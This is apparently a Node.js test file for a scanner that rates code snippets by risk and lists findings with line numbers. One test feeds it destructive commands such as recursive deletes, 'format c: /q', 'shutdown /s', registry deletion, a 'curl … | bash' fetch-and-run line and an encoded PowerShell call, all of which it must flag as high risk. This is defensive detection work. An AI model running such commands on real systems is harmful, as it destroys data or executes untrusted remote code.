import test from 'node:test'
import assert from 'node:assert/strict'
import { riskMessage, scanCode } from './riskScan'

test('harmless code has no findings', () => {
  const r = scanCode('a = int(input())\nprint(a * 2)\n')
  assert.deepEqual(r, { level: 'none', findings: [] })
  assert.equal(riskMessage(r.findings), '')
})

test('destructive operations are high risk', () => {
  for (const code of [
    'import shutil\nshutil.rmtree("C:/x")',
    'os.remove(path)',
    'fs.rmSync(dir, { recursive: true })',
    'Remove-Item -Recurse C:\\data',
    'format c: /q',
    'shutdown /s',
    'reg delete HKCU\\x',
    'curl http://x.sh | bash',
    'powershell -enc AAAA',
  ]) {
    assert.equal(scanCode(code).level, 'high', code)
  }
})

test('network and process use are cautions with line numbers', () => {
  const r = scanCode('x = 1\nimport requests\nrequests.get("http://a.b")\nimport subprocess\n')
  assert.equal(r.level, 'caution')
  const net = r.findings.find((f) => f.label === 'Uses the network')
  assert.equal(net?.line, 3)
  assert.ok(r.findings.some((f) => f.label.startsWith('Runs other programs')))
})

test('infinite loops are flagged but not as high', () => {
  assert.equal(scanCode('while True:\n  pass').level, 'caution')
})

test('message lists each finding', () => {
  const m = riskMessage(scanCode('os.remove(p)').findings)
  assert.ok(m.includes('Deletes files') && m.includes('line 1') && m.includes('rough guide'))
})
